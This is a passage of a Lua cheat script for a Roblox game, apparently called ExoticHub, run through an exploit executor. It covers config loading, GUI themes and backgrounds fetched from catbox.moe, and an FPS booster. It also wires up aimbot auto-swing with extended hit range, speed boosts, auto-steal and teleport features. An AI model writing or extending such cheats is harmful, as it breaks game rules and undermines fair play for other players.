	elseif prefix == "P:" then
	if k == "menuPos" then
	local mx, my = v:match("(-?%d+),(-?%d+)")
	if mx and my then _G["_ExoticHub_UI_MenuPos"] = { x = tonumber(mx), y = tonumber(my) } end
	elseif k == "toggleBtn" then
	local bx, by = v:match("(-?%d+),(-?%d+)")
	if bx and by then _G["_ExoticHub_UI_BtnPos"] = { x = tonumber(bx), y = tonumber(by) } end
	elseif k == "speedFrame" then
	local sx, sy = v:match("(-?%d+),(-?%d+)")
	if sx and sy then _G["_ExoticHub_UI_SpeedFramePos"] = { x = tonumber(sx), y = tonumber(sy) } end
	elseif k == "enemyWidget" then
	local ex, ey = v:match("(-?%d+),(-?%d+)")
	if ex and ey then _G["_ExoticHub_UI_EnemyWidgetPos"] = { x = tonumber(ex), y = tonumber(ey) } end
	elseif k == "autoGrabBar" then
	local ax, ay = v:match("(-?%d+),(-?%d+)")
	if ax and ay then _G["_ExoticHub_UI_AutoGrabBarPos"] = { x = tonumber(ax), y = tonumber(ay) } end
	elseif k == "autoGrabBarSize" then
	local num = tonumber(v)
	if num then _G["_ExoticHub_UI_AutoGrabBarSize"] = num end
	elseif k == "modernMini" then
	local mx, my = v:match("(-?%d+),(-?%d+)")
	if mx and my then _G["_ExoticHub_UI_ModernMiniPos"] = { x = tonumber(mx), y = tonumber(my) } end
	elseif k == "fpsMs" then
	local mx, my = v:match("(-?%d+),(-?%d+)")
	if mx and my then _G["_ExoticHub_UI_FpsMsPos"] = { x = tonumber(mx), y = tonumber(my) } end
	else
	local quickName = k:match("^quickBtn_(.+)$")
	if quickName then
	local qx, qy = v:match("^(-?%d+),(-?%d+)")
	if qx and qy then quickButtonPositions[quickName] = { x = tonumber(qx), y = tonumber(qy) } end
	else
	local mobileName = k:match("^mobileBtn_(.+)$")
	if mobileName then
	local bx, by = v:match("^(-?%d+),(-?%d+)")
	if bx and by then
	_G["_ExoticHub_UI_MobileBtnPos"] = _G["_ExoticHub_UI_MobileBtnPos"] or {}
	local pos = { x = tonumber(bx), y = tonumber(by) }
	local sx, sy = v:match(":(-?%d+):(-?%d+)$")
	if sx and sy then pos.xs = tonumber(sx); pos.ys = tonumber(sy) end
	_G["_ExoticHub_UI_MobileBtnPos"][mobileName] = pos
	end
	end
	end
	end
	end
	end
	end
	end
	_L.loadConfig()
	if toggleStates["Potato Graphics"] == nil then toggleStates["Potato Graphics"] = false end
	for _, _rm in ipairs({"Skeleton ESP", "Purple Sky", "Saturated Colors"}) do
		toggleStates[_rm] = false
	end
	selectedIntroMusicIndex = math.clamp(tonumber(selectedIntroMusicIndex) or 1, 1, 15)
	_G.__ExoticIntroMusicIndex = selectedIntroMusicIndex
	if not tonumber(speedValues.InfJumpPower) then speedValues.InfJumpPower = 55 end
	if tonumber(speedValues.NormalBoost) == 55 and tonumber(speedValues.NormalSteal) == 55
	and tonumber(speedValues.LaggerBoost) == 55 and tonumber(speedValues.LaggerSteal) == 55 then
		speedValues.NormalBoost, speedValues.NormalSteal = 59, 29
		speedValues.LaggerBoost, speedValues.LaggerSteal = 40, 20
	end
	if not tonumber(autoStealValues.DelayRadius) then autoStealValues.DelayRadius = 8 end
	if not tonumber(autoStealValues.StopPercent) then autoStealValues.StopPercent = 75 end
	_G.__ExoticAutoStealDelayRadius = autoStealValues.DelayRadius
	_G.__ExoticAutoStealStopPercent = autoStealValues.StopPercent
	normalSpeed = math.max(1, math.floor(tonumber(speedValues.NormalBoost) or 59))
	carrySpeed = math.max(1, math.floor(tonumber(speedValues.NormalSteal) or 29))
	laggerSpeed = math.max(1, math.floor(tonumber(speedValues.LaggerBoost) or 40))
	speedValues.NormalBoost = normalSpeed
	speedValues.NormalSteal = carrySpeed
	speedValues.LaggerBoost = laggerSpeed
	speedValues.LaggerSteal = math.max(1, math.floor(tonumber(speedValues.LaggerSteal) or 20))
	_G.__batVersion = math.clamp(math.floor(tonumber(_G.__batVersion) or 1), 1, 2)
	_G.__tpBatV2Distance = 3
	_G["_ExoticHub_UI_MenuUi"] = (tostring(_G["_ExoticHub_UI_MenuUi"] or "1") == "2") and "2" or "1"
	_G.__ExoticMenuStyle = "2"
	_G["_ExoticHub_UI_AutoGrabBarStyle"] = "4"
	_G["_ExoticHub_UI_AutoGrabSkin"] = "V2" -- fixed; toggled only via Steal category
	-- Resolve only after both config keys have been read, in either order.
	_L.setAimChoice(_G._AdaptBatMode == "BYPASS" and (_G._AdaptBatVersion == 3 and "Bypass V3" or "Bypass") or "Normal")
	speedValues.CypherAimbotApproachSpeed = math.clamp(math.floor(tonumber(speedValues.CypherAimbotApproachSpeed) or 57), 1, 120)
	-- Shared hit controls for Normal, Bypass and Bypass V3.
	do
		local pending
		function _L.cancelPerfectHit()
			if pending then pending:Disconnect(); pending = nil end
		end
		function _L.swingRange(normalRange)
			if _G.__BubbleHardHitEnabled == true then return speedValues.HardHitRange end
			return normalRange
		end
		function _L.isBatTool(tool)
			if not tool or not tool:IsA("Tool") then return false end
			local name = tool.Name:lower()
			return name:find("bat", 1, true) ~= nil or name:find("slap", 1, true) ~= nil
		end
		function _L.findSwingTool()
			local char = Player.Character
			if not char then return nil end
			for _, parent in ipairs({char, Player:FindFirstChildOfClass("Backpack")}) do
				for _, tool in ipairs(parent:GetChildren()) do
					if _L.isBatTool(tool) then return tool end
				end
			end
			return nil
		end
		-- Bubble's three attempts use the equipped tool's normal activation path.
		-- Never activate a different item, change Enabled, or call arbitrary remotes.
		local function perfectHitSwing(bat, target, baseRange)
			if pending or not _G.__BubblePerfectHitEnabled or not toggleStates.Aimbot then return end
			local char = Player.Character
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			local root = char and char:FindFirstChild("HumanoidRootPart")
			bat = bat or _L.findSwingTool()
			if not root or not hum or not _L.isBatTool(bat) then return end
			if bat.Parent ~= char then pcall(hum.EquipTool, hum, bat) end
			local attempts, started = 0, os.clock()
			local function attempt()
				if not exoticRuntimeState.alive or not _G.__BubblePerfectHitEnabled
					or not toggleStates.Aimbot or _G.__BubbleAutoSwingEnabled == false
					or _G.dropActive or _G.IsDropping or _G.__ExoticDropActive
					or Player.Character ~= char or root.Parent ~= char or hum.Health <= 0
					or bat.Parent ~= char or os.clock() - started > 0.11 then
					_L.cancelPerfectHit()
					return
				end
				if target then
					local th = target.Parent and target.Parent:FindFirstChildOfClass("Humanoid")
					if not th or th.Health <= 0 or (target.Position - root.Position).Magnitude > _L.swingRange(baseRange or 8) then
						_L.cancelPerfectHit()
						return
					end
				end
				attempts += 1
				if bat.Enabled then pcall(bat.Activate, bat) end
				if attempts >= 3 then _L.cancelPerfectHit() end
			end
			pending = RunService.Heartbeat:Connect(attempt)
			attempt()
		end
		_G.__BubblePerfectHitSwing = perfectHitSwing
		FeaturePostToggle["Perfect Hit"] = function(on)
			toggleStates["Perfect Hit"] = on == true
			_G.__BubblePerfectHitEnabled = on == true
			if not on then _L.cancelPerfectHit() end
		end
		FeaturePostToggle["Hard Hit"] = function(on)
			toggleStates["Hard Hit"] = on == true
			_G.__BubbleHardHitEnabled = on == true
		end
		_L.setHardHitRange(speedValues.HardHitRange)
		FeaturePostToggle["Perfect Hit"](toggleStates["Perfect Hit"])
		FeaturePostToggle["Hard Hit"](toggleStates["Hard Hit"])
		_G.__ExoticTrackStopper(function()
			_L.cancelPerfectHit()
			if _G.__BubblePerfectHitSwing == perfectHitSwing then
				_G.__BubblePerfectHitSwing = nil
				_G.__BubblePerfectHitEnabled, _G.__BubbleHardHitEnabled = false, false
			end
		end)
	end
	-- End shared hit controls.
	_L.refreshVioletteSkinCatalog()
	if type(_G.__ExoticPanelVisible) == "boolean" then
	toggleStates["Toggle UI"] = _G.__ExoticPanelVisible
	else
	_G.__ExoticPanelVisible = toggleStates["Toggle UI"] ~= false
	toggleStates["Toggle UI"] = _G.__ExoticPanelVisible
	end
	if _G._RaVeSpeedMethod ~= "V1" and _G._RaVeSpeedMethod ~= "V2" then _G._RaVeSpeedMethod = "V1" end
	carrySpeedMode = (_G._RaVeSpeedMethod == "V1") and "v1" or "v2"
	_G.__batVersion = math.clamp(math.floor(tonumber(_G.__batVersion) or 1), 1, 2)
	_G.__tpBatV2Distance = 3
	laggerEnabled = (selectedMode == "Lagger")
	speedToggled = toggleStates["Carry Speed"]
	if selectedMode == "Normal" and normalCarryManualOverride then
		speedToggled = normalCarrySelected
	elseif selectedMode == "Lagger" and laggerCarryManualOverride then
		speedToggled = laggerCarrySelected
	end
	toggleStates["Carry Speed"] = speedToggled
	toggleStates["TP Bat"] = false
	toggleStates["Korblox"] = false
	pcall(function()
	local character = Player.Character
	if not character then return end
	for _, child in ipairs(character:GetChildren()) do
	if child.Name == "Korblox_RightLeg" then
	child:Destroy()
	end
	end
	for _, partName in ipairs({"RightUpperLeg", "RightLowerLeg", "RightFoot"}) do
	local limb = character:FindFirstChild(partName)
	if limb and limb:IsA("BasePart") then
	limb.Transparency = 0
	limb.CanCollide = true
	end
	end
	end)
	toggleStates["Autoplay"] = false
	toggleStates["Lagger"] = laggerEnabled
	_G.__ExoticAimbotActive = toggleStates["Aimbot"] == true
	_G.__ExoticTPBatActive = toggleStates["TP Bat"] == true
	_L.mobileButtonPositions = _G["_ExoticHub_UI_MobileBtnPos"] or {}
	_G.__ExoticModernGuiActive = true
	local coreGui = game:GetService("CoreGui")
	_L.existing = Player.PlayerGui:FindFirstChild("Exotic_Panel") or coreGui:FindFirstChild("Exotic_Panel")
	if _L.existing then _L.existing:Destroy() end
	local ScreenGui = Instance.new("ScreenGui")
	ScreenGui.Name = "ExoticHub"
	ScreenGui.Enabled = false
	ScreenGui.ResetOnSpawn = false
	ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	ScreenGui.DisplayOrder = 9999999
	ScreenGui.IgnoreGuiInset = true
	pcall(function() ScreenGui.Parent = coreGui end)
	if not ScreenGui.Parent then ScreenGui.Parent = Player.PlayerGui end
	_L.vp = workspace.CurrentCamera.ViewportSize
	GUI_METRICS = {
	sectionPad = isMobile and 4 or 6, sectionGap = isMobile and 4 or 6,
	sectionHeaderH = isMobile and 16 or 20, toggleH = isMobile and 44 or 62,
	compactRowH = isMobile and 30 or 36, compactCardH = isMobile and 28 or 32,
	toggleTextSize = isMobile and 9 or 10, bindW = isMobile and 34 or 40,
	bindH = isMobile and 16 or 20, bindTextSize = isMobile and 8 or 9,
	}
		_L.PANEL_W = _G.__ExoticRealMobile and math.clamp(math.floor(_L.vp.X * 0.9), 300, 420) or math.min(410, math.floor(_L.vp.X * 0.58))
	_L.PANEL_H = _G.__ExoticRealMobile and math.clamp(math.floor(_L.vp.Y * 0.94), 420, 900) or math.min(470, math.floor(_L.vp.Y * 0.72))
	local Panel = Instance.new("Frame")
	Panel.Name = "Panel"
	Panel.Active = true
	Panel.Size = UDim2.new(0, _L.PANEL_W, 0, _L.PANEL_H)
	local savedMenuPos = _G["_ExoticHub_UI_MenuPos"]
	if _G.__ExoticRealMobile then
		Panel.Position = UDim2.new(0.5, -math.floor(_L.PANEL_W / 2), 0.5, -math.floor(_L.PANEL_H / 2))
	elseif savedMenuPos then
		local mx, my = placeInsideViewport(Panel, 0, savedMenuPos.x, 0, savedMenuPos.y)
		Panel.Position = UDim2.new(0, mx, 0, my)
	else
		Panel.Position = UDim2.new(1, -_L.PANEL_W - 20, 0.5, -_L.PANEL_H / 2)
	end
	Panel.BackgroundTransparency = 1
	Panel.BorderSizePixel = 0
	Panel.Visible = false
	Panel.Parent = ScreenGui
	local SidebarHeader = Instance.new("Frame")
	SidebarHeader.Name = "LegacyHeaderStub"
	SidebarHeader.BackgroundTransparency = 1
	SidebarHeader.Visible = false
	SidebarHeader.Parent = Panel
	FPSLabel = Instance.new("TextLabel")
	FPSLabel.BackgroundTransparency = 1
	FPSLabel.Visible = false
	FPSLabel.Parent = SidebarHeader
	PingLabel = Instance.new("TextLabel")
	PingLabel.BackgroundTransparency = 1
	PingLabel.Visible = false
	PingLabel.Parent = SidebarHeader
	local ContentArea = Instance.new("Frame")
	ContentArea.Name = "LegacyContentStub"
	ContentArea.BackgroundTransparency = 1
	ContentArea.Visible = false
	ContentArea.Parent = Panel
	_L.AZZURRO_BACKGROUND = "rbxassetid://111949903851987"
	_L.AZZURRO_BACKGROUND_2 = "rbxassetid://135181794444219"
	local EXOTIC_MENU_BACKGROUND_IDS = {
		"rbxassetid://90631990302263", -- bg 1
		"rbxassetid://135181794444219", -- bg 8
	}
	_L.EXOTIC_DEFAULT_BG_INDEX = 1
	_L.PURPLE_CUSTOM_BG_URL = "https://files.catbox.moe/lz2cw8.png"
	local PURPLE_CUSTOM_BG_FILE = "ExoticPurpleMenuBg.png"
	_L.PURPLE_BACKGROUND_IDS = {
		"rbxassetid://90631990302263", -- fallback until custom asset loads
		"rbxassetid://135181794444219",
	}
	task.spawn(function()
		pcall(function()
			if type(isfile) ~= "function" or type(writefile) ~= "function" then return end
			if type(getcustomasset) ~= "function" and type(getsynasset) ~= "function" then return end
			if not isfile(PURPLE_CUSTOM_BG_FILE) then
				local data = game:HttpGet(_L.PURPLE_CUSTOM_BG_URL)
				if type(data) ~= "string" or #data < 1000 then return end
				writefile(PURPLE_CUSTOM_BG_FILE, data)
			end
			if not isfile(PURPLE_CUSTOM_BG_FILE) then return end
			local asset
			if getcustomasset then
				asset = getcustomasset(PURPLE_CUSTOM_BG_FILE)
			elseif getsynasset then
				asset = getsynasset(PURPLE_CUSTOM_BG_FILE)
			end
			if type(asset) ~= "string" or asset == "" then return end
			_L.PURPLE_BACKGROUND_IDS = {
				asset,
				"rbxassetid://90631990302263",
				"rbxassetid://135181794444219",
			}
			_G.__ExoticPurpleCustomBgAsset = asset
			if type(_G.__ExoticLoadBackgroundSet) == "function" then
				pcall(_G.__ExoticLoadBackgroundSet)
			end
			local ct = tostring(_G["_ExoticHub_UI_ColorTheme"] or "purple"):lower()
			if ct == "purple" then
				if not _G["_ExoticHub_UI_BgUserPicked"] then
					_G["_ExoticHub_UI_BgIndex"] = 1
				end
				if type(_G.__ExoticApplyMenuBackgroundThemeTint) == "function" then
					pcall(_G.__ExoticApplyMenuBackgroundThemeTint)
				end
			end
		end)
	end)
	local halloweenBackgroundIds = {
		"rbxassetid://110140566078462",
		"rbxassetid://119491589435966",
		"rbxassetid://86712509396841",
		"rbxassetid://115430236300006",
		"rbxassetid://134513002746675",
	}
	_L.halloweenBgIndex = math.clamp(tonumber(_G["_ExoticHub_UI_HalloweenBgIndex"]) or 1, 1, #halloweenBackgroundIds)
	_G["_ExoticHub_UI_HalloweenBgIndex"] = _L.halloweenBgIndex
	local function getHalloweenBackground()
		local idx = math.clamp(tonumber(_G["_ExoticHub_UI_HalloweenBgIndex"]) or _L.halloweenBgIndex or 1, 1, #halloweenBackgroundIds)
		_L.halloweenBgIndex = idx
		return halloweenBackgroundIds[idx] or halloweenBackgroundIds[1]
	end
	_L.HALLOWEEN_BACKGROUND = getHalloweenBackground()
	_L.AZURE_BACKGROUND_IDS = EXOTIC_MENU_BACKGROUND_IDS
	_L.GREEN_BACKGROUND_IDS = EXOTIC_MENU_BACKGROUND_IDS
	_L.RED_BACKGROUND_IDS = EXOTIC_MENU_BACKGROUND_IDS
	_L.PINK_BACKGROUND_IDS = EXOTIC_MENU_BACKGROUND_IDS
	_G.__ExoticBWBackgroundIds = EXOTIC_MENU_BACKGROUND_IDS
	local backgroundIds = {}
	_L.DUEL_CUSTOM_BG_URL = "https://files.catbox.moe/x45r1o.jpeg"
	_L.DUEL_CUSTOM_BG_FILE = "AwokenDuelsBackground.jpeg"
	_L.duelBackgroundChoice = (_G.__AwokenBackgroundChoice == "original") and "original" or "awoken"
	local duelCustomBackgroundAsset = nil
	function _L.loadDuelCustomBackground()
		if duelCustomBackgroundAsset then return duelCustomBackgroundAsset end
		local ok, asset = pcall(function()
			if type(isfile) ~= "function" or type(writefile) ~= "function" then return nil end
			if not isfile(_L.DUEL_CUSTOM_BG_FILE) then
				local data = game:HttpGet(_L.DUEL_CUSTOM_BG_URL)
				if type(data) ~= "string" or #data < 1000 then return nil end
				writefile(_L.DUEL_CUSTOM_BG_FILE, data)
			end
			if type(getcustomasset) == "function" then return getcustomasset(_L.DUEL_CUSTOM_BG_FILE) end
			if type(getsynasset) == "function" then return getsynasset(_L.DUEL_CUSTOM_BG_FILE) end
			return nil
		end)
		if ok and type(asset) == "string" and asset ~= "" then duelCustomBackgroundAsset = asset end
		return duelCustomBackgroundAsset
	end
	function _L.loadBackgroundSet()
		local ct = _G["_ExoticHub_UI_ColorTheme"]
		local list = EXOTIC_MENU_BACKGROUND_IDS
		if ct == "purple" then list = _L.PURPLE_BACKGROUND_IDS
		elseif ct == "green" then list = _L.GREEN_BACKGROUND_IDS
		elseif ct == "blue" or ct == "azure" then list = _L.AZURE_BACKGROUND_IDS
		elseif ct == "red" then list = _L.RED_BACKGROUND_IDS
		elseif ct == "pink" then list = _L.PINK_BACKGROUND_IDS
		elseif ct == "black" or ct == "bw" then list = (_G.__ExoticBWBackgroundIds or EXOTIC_MENU_BACKGROUND_IDS)
		end
		for i = #backgroundIds, 1, -1 do backgroundIds[i] = nil end
		for i, id in ipairs(list) do backgroundIds[i] = id end
	end
	do
		local ct0 = _G["_ExoticHub_UI_ColorTheme"]
		local allowed = { azure=true, purple=true, black=true, bw=true, green=true, blue=true, red=true, pink=true }
		if ct0 == "yellow" or ct0 == "grey" or ct0 == "gray" then
			_G["_ExoticHub_UI_ColorTheme"] = "purple"
			ct0 = "purple"
		end
		if not allowed[tostring(ct0 or "")] then
			_G["_ExoticHub_UI_ColorTheme"] = "purple"
		end
		if ct0 == "bw" then _G["_ExoticHub_UI_ColorTheme"] = "black" end
	end
	_L.loadBackgroundSet()
	_G.__ExoticLoadBackgroundSet = function()
		_L.loadBackgroundSet()
		pcall(function()
			if type(_G.__refreshSpeedBillboards) == "function" then _G.__refreshSpeedBillboards() end
			if type(_G.__ExoticRefreshHalloweenOverhead) == "function" then _G.__ExoticRefreshHalloweenOverhead() end
		end)
	end
	_G.__ExoticGetMenuBackgroundImage = function()
		pcall(function()
			if type(_G.__ExoticLoadBackgroundSet) == "function" then _G.__ExoticLoadBackgroundSet() end
		end)
		if _L.duelBackgroundChoice == "awoken" then
			local awokenAsset = _L.loadDuelCustomBackground()
			if type(awokenAsset) == "string" and awokenAsset ~= "" then return awokenAsset end
		end
		if _G.__ExoticHalloweenMode == true or (toggleStates and toggleStates["Halloween Mode"] == true) then
			local okH, hImg = pcall(getHalloweenBackground)
			if okH and type(hImg) == "string" and hImg ~= "" then return hImg end
			local list = type(halloweenBackgroundIds) == "table" and halloweenBackgroundIds or nil
			local hi = math.clamp(tonumber(_G["_ExoticHub_UI_HalloweenBgIndex"]) or 1, 1, list and math.max(1, #list) or 1)
			if list and list[hi] then return list[hi] end
		end
		local bi = math.clamp(tonumber(_G["_ExoticHub_UI_BgIndex"]) or 1, 1, math.max(1, #backgroundIds))
		if backgroundIds[bi] then return backgroundIds[bi] end
		if BgImage and BgImage.Image and BgImage.Image ~= "" then return BgImage.Image end
		return "rbxassetid://111949903851987"
	end
	_G["_ExoticHub_UI_BgPicked"] = true
	_L.defaultBgIdx = math.clamp(_L.EXOTIC_DEFAULT_BG_INDEX or 7, 1, math.max(1, #backgroundIds))
	local bgIndex = math.clamp(tonumber(_G["_ExoticHub_UI_BgIndex"]) or _L.defaultBgIdx, 1, math.max(1, #backgroundIds))
	if not _G["_ExoticHub_UI_BgIndex"] or _G["_ExoticHub_UI_BgIndex"] < 1 then
		bgIndex = _L.defaultBgIdx
	end
	if not _G["_ExoticHub_UI_BgUserPicked"] then
		bgIndex = _L.defaultBgIdx
	end
	_G["_ExoticHub_UI_BgIndex"] = bgIndex
	_G.__ExoticIntroImage = _L.AZZURRO_BACKGROUND
	local BgImage = Instance.new("ImageLabel")
	BgImage.Name = "LegacyBackgroundStub"
	BgImage.BackgroundTransparency = 1
	BgImage.Image = backgroundIds[bgIndex]
	BgImage.Visible = false
	BgImage.Parent = Panel
	function _L.exoticMenuBgTintForTheme(ct)
		ct = tostring(ct or _G["_ExoticHub_UI_ColorTheme"] or "purple"):lower()
		if _G.__ExoticHalloweenMode == true or (toggleStates and toggleStates["Halloween Mode"] == true) then
			return Color3.fromRGB(255, 140, 40)
		end
		if ct == "black" or ct == "bw" then return Color3.fromRGB(175, 175, 185) end
		if ct == "blue" or ct == "azure" then return Color3.fromRGB(90, 165, 255) end
		if ct == "green" then return Color3.fromRGB(105, 220, 150) end
		if ct == "red" then return Color3.fromRGB(239, 90, 90) end
		if ct == "pink" then return Color3.fromRGB(255, 120, 190) end
		if ct == "yellow" then return Color3.fromRGB(255, 214, 70) end
		if ct == "grey" or ct == "gray" then return Color3.fromRGB(160, 160, 170) end
		return Color3.fromRGB(190, 125, 255) -- purple
	end
	_G.__ExoticMenuBgTintForTheme = _L.exoticMenuBgTintForTheme
		function _L.applyMenuBackgroundThemeTint()
			local bi = math.clamp(tonumber(_G["_ExoticHub_UI_BgIndex"]) or _L.EXOTIC_DEFAULT_BG_INDEX or 1, 1, math.max(1, #backgroundIds))
			local img = backgroundIds[bi] or (EXOTIC_MENU_BACKGROUND_IDS and EXOTIC_MENU_BACKGROUND_IDS[_L.EXOTIC_DEFAULT_BG_INDEX or 1]) or "rbxassetid://90631990302263"
			if _L.duelBackgroundChoice == "awoken" and duelCustomBackgroundAsset then img = duelCustomBackgroundAsset end
		local tint = _L.exoticMenuBgTintForTheme()
		if BgImage then
			BgImage.Image = img
			pcall(function() BgImage.ImageColor3 = tint end)
		end
		local bg = background
		pcall(function()
			if not (bg and bg.Parent) then
				local sg = (ScreenGui and ScreenGui.Parent) and ScreenGui or nil
				if not sg and Player and Player:FindFirstChild("PlayerGui") then
					sg = Player.PlayerGui:FindFirstChild("ExoticHub") or Player.PlayerGui:FindFirstChild("ExoticHubUI")
				end
				if sg then
					bg = sg:FindFirstChild("BackgroundImage", true)
				end
			end
		end)
		if bg then
			bg.Image = img
			bg.ImageColor3 = tint
			bg.ImageTransparency = 0.05
			if toggleStates and toggleStates["Background Image"] ~= false then
				bg.Visible = true
			end
		end
		_G.__ExoticCurrentMenuBgImage = img
		_G.__ExoticCurrentMenuBgTint = tint
		if type(_G.__ExoticApplyMainBgFrame) == "function" then pcall(_G.__ExoticApplyMainBgFrame, bg, bi) end
		if type(_G.__ExoticApplyLaggerPanelTheme) == "function" then pcall(_G.__ExoticApplyLaggerPanelTheme) end
		if type(_G.__ExoticFixMenuShape) == "function" then pcall(_G.__ExoticFixMenuShape) end
	end
		_G.__ExoticApplyMenuBackgroundThemeTint = _L.applyMenuBackgroundThemeTint
		task.spawn(function()
			local asset = _L.loadDuelCustomBackground()
			if asset and _L.duelBackgroundChoice == "awoken" then pcall(_L.applyMenuBackgroundThemeTint) end
		end)
	local HeaderBgBtn = Instance.new("TextButton")
	HeaderBgBtn.Name = "LegacyBackgroundButtonStub"
	HeaderBgBtn.Visible = false
	HeaderBgBtn.Parent = Panel
	if type(_G.__ExoticPreserveOptimizerUI) ~= "function" then
	_G.__ExoticPreserveOptimizerUI = function(obj)
	if not obj then return true end
	if obj:IsA("GuiObject") or obj:IsA("LayerCollector") or obj:IsA("GuiBase2d") then return true end
	local n = obj.Name
	if n == "PredictionSphere" or n == "GreenDuelsBB" or n == "Headless_Headless" or n:sub(1, 8) == "Korblox_" then return true end
	local p = obj.Parent
	if p and (p:IsA("BillboardGui") or p:IsA("SurfaceGui") or p:IsA("LayerCollector")) then return true end
	return false
	end
	end
	_G.__ExoticDerenderOwner = nil
	_G.__ExoticReleaseGraphics = function(_name)
		_G.__ExoticDerenderOwner = nil
	end
	_G.__ExoticExclusiveGraphics = function(_name)
		_G.__ExoticDerenderOwner = nil
	end
	do
	local fpsBoostDescConn = nil
	local fpsBoostCharConn = nil
	local fpsBoostActive = false
	local fpsBoostWalkCancel = nil
	local fpsBoostCharWalkCancel = nil
	local fpsBoostProcessed = setmetatable({}, { __mode = "k" })
	local fpsBoostSavedLighting = nil
	local function stripVisuals(obj)
	if not fpsBoostActive or not obj then return end
	if fpsBoostProcessed[obj] then return end
	local model = obj:FindFirstAncestorOfClass("Model")
	local isPlr = model and Players:GetPlayerFromCharacter(model) ~= nil
	local isLocalChar = model and model == Player.Character
	if isLocalChar then
		if obj:IsA("SpecialMesh") or obj:IsA("BasePart") then return end
		if obj:GetAttribute("_ExoticVioletteSkin") or obj:GetAttribute("_ExoticSkin") then return end
		if obj.Name and (obj.Name:sub(1, 8) == "Korblox_" or obj.Name == "Headless_Headless") then return end
	end
	fpsBoostProcessed[obj] = true
	if not isPlr and not isLocalChar then
		if obj:IsA("Animator") then
			pcall(function() for _, track in ipairs(obj:GetPlayingAnimationTracks()) do track:Stop(0) end end)
		end
		if obj:IsA("Animation") then pcall(function() obj:Destroy() end); return end
		if obj:IsA("AnimationController") then
			pcall(function()
				local animator = obj:FindFirstChildOfClass("Animator")
				if animator then for _, track in ipairs(animator:GetPlayingAnimationTracks()) do track:Stop(0) end end
			end)
		end
	end
	if not isPlr then
		if obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam") or obj:IsA("Smoke") or obj:IsA("Fire") or obj:IsA("Sparkles") or obj:IsA("Highlight") then
			pcall(function() obj.Enabled = false end)
		end
		if obj:IsA("Explosion") then pcall(function() obj:Destroy() end) end
		if obj:IsA("MeshPart") then pcall(function() obj.TextureID = "" end) end
	end
	if obj:IsA("BasePart") and not isLocalChar then
		pcall(function()
			obj.Material = Enum.Material.Plastic
			obj.Reflectance = 0
			obj.CastShadow = false
		end)
	end
	if (obj:IsA("SurfaceAppearance") or obj:IsA("Texture") or obj:IsA("Decal")) and not isLocalChar then
		pcall(function() obj:Destroy() end)
	end
	end
	local function processAllDescendants()
	if fpsBoostWalkCancel then fpsBoostWalkCancel() end
	fpsBoostWalkCancel = _G.__ExoticWalkDescendantsBatched(workspace, stripVisuals, function()
	return fpsBoostActive
	end)
	end
	local function startFPSBoost()
	if fpsBoostActive then return end
	if _G.__ExoticExclusiveGraphics then _G.__ExoticExclusiveGraphics("FPS Boost") end
	fpsBoostActive = true
	fpsBoostProcessed = setmetatable({}, { __mode = "k" })
	pcall(function()
		fpsBoostSavedLighting = {
			GlobalShadows = Lighting.GlobalShadows,
			FogEnd = Lighting.FogEnd,
			FogStart = Lighting.FogStart,
			EnvironmentDiffuseScale = Lighting.EnvironmentDiffuseScale,
			EnvironmentSpecularScale = Lighting.EnvironmentSpecularScale,
		}
		Lighting.GlobalShadows = false
		Lighting.FogEnd = 1000000
		Lighting.FogStart = 0
		Lighting.EnvironmentDiffuseScale = 0
		Lighting.EnvironmentSpecularScale = 0
		for _, v in pairs(Lighting:GetChildren()) do
			if v:IsA("BloomEffect") or v:IsA("BlurEffect") or v:IsA("ColorCorrectionEffect")
				or v:IsA("SunRaysEffect") or v:IsA("DepthOfFieldEffect") or v:IsA("Atmosphere") then
				pcall(function() v:Destroy() end)
			end
		end
	end)
	pcall(function() if setfpscap then setfpscap(999999999) end end)
	if fpsBoostDescConn then fpsBoostDescConn:Disconnect() end
	fpsBoostDescConn = workspace.DescendantAdded:Connect(function(obj)
	if fpsBoostActive then pcall(stripVisuals, obj) end
	end)
	processAllDescendants()
	if fpsBoostCharConn then fpsBoostCharConn:Disconnect() end
	fpsBoostCharConn = Player.CharacterAdded:Connect(function(char)
	task.wait(0.5)
	if fpsBoostActive then
	if fpsBoostCharWalkCancel then fpsBoostCharWalkCancel() end
	fpsBoostCharWalkCancel = _G.__ExoticWalkDescendantsBatched(char, stripVisuals, function() return fpsBoostActive end)
	end
	end)
	end
	local function stopFPSBoost()
	if not fpsBoostActive then return end
	fpsBoostActive = false
	if _G.__ExoticReleaseGraphics then _G.__ExoticReleaseGraphics("FPS Boost") end
	if fpsBoostWalkCancel then fpsBoostWalkCancel(); fpsBoostWalkCancel = nil end
	if fpsBoostCharWalkCancel then fpsBoostCharWalkCancel(); fpsBoostCharWalkCancel = nil end
	if fpsBoostDescConn then fpsBoostDescConn:Disconnect(); fpsBoostDescConn = nil end
	if fpsBoostCharConn then fpsBoostCharConn:Disconnect(); fpsBoostCharConn = nil end
	fpsBoostProcessed = setmetatable({}, { __mode = "k" })
	pcall(function()
		if fpsBoostSavedLighting then
			Lighting.GlobalShadows = fpsBoostSavedLighting.GlobalShadows
			Lighting.FogEnd = fpsBoostSavedLighting.FogEnd
			Lighting.FogStart = fpsBoostSavedLighting.FogStart
			Lighting.EnvironmentDiffuseScale = fpsBoostSavedLighting.EnvironmentDiffuseScale
			Lighting.EnvironmentSpecularScale = fpsBoostSavedLighting.EnvironmentSpecularScale
		end
		if setfpscap then setfpscap(60) end
	end)
	end
	_G.__refreshFPSBoost = startFPSBoost
	_G.__stopFPSBoost = stopFPSBoost
	FeaturePostToggle["FPS Boost"] = function(active)
	if active then startFPSBoost() else stopFPSBoost() end
	end
	end
	;(function()
	local active, generation = false, 0
	local connections = {}
	local saved = setmetatable({}, { __mode = "k" })
	local detached = {}
	local animators = setmetatable({}, { __mode = "k" })
	local stoppedTracks = setmetatable({}, { __mode = "k" })
	local scanCancel = nil
	local appliedOnce = setmetatable({}, { __mode = "k" })
	local SKY_FACES = {"SkyboxBk", "SkyboxDn", "SkyboxFt", "SkyboxLf", "SkyboxRt", "SkyboxUp", "SunTextureId", "MoonTextureId"}
	local pending = {}
	local pendingHead = 1
	local drainConn = nil
	local function change(object, property, value)
	local original = object[property]
	if original == value then return end
	object[property] = value
	local properties = saved[object]
	if not properties then properties = {}; saved[object] = properties end
	if not properties[property] then properties[property] = { value = original } end
	end
	local function isProtectedVisual(object)
	local char = Player.Character
	if char and (object == char or object:IsDescendantOf(char)) then return true end
	local parent = object
